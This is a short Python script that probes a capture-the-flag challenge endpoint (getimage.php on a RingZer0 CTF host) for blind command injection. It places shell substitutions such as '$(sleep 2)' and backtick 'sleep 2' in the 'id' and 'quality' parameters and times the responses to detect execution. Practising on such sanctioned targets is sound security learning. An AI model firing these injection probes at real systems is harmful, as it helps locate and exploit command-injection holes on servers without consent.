#!/usr/bin/env python3
import statistics
import time
from urllib.parse import quote

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327/getimage.php"

CASES = [
    ("baseline", f"{ROOT}?id=1&quality=75"),
    ("quality_sub_sleep", f"{ROOT}?id=1&quality=" + quote("75$(sleep 2)")),
    ("quality_backtick_sleep", f"{ROOT}?id=1&quality=" + quote("75`sleep 2`")),
    ("id_sub_sleep", f"{ROOT}?id=" + quote("1$(sleep 2)") + "&quality=75"),
    ("id_backtick_sleep", f"{ROOT}?id=" + quote("1`sleep 2`") + "&quality=75"),
]

for name, url in CASES:
    times = []
    for _ in range(2):
        start = time.monotonic()
        try:
            r = requests.get(url, timeout=8)
            status = r.status_code
            size = len(r.content)
        except Exception as e:
            status = type(e).__name__
            size = -1
        elapsed = time.monotonic() - start
        times.append(elapsed)
        print(name, "status", status, "size", size, "elapsed", f"{elapsed:.3f}")
    print(name, "median", f"{statistics.median(times):.3f}")
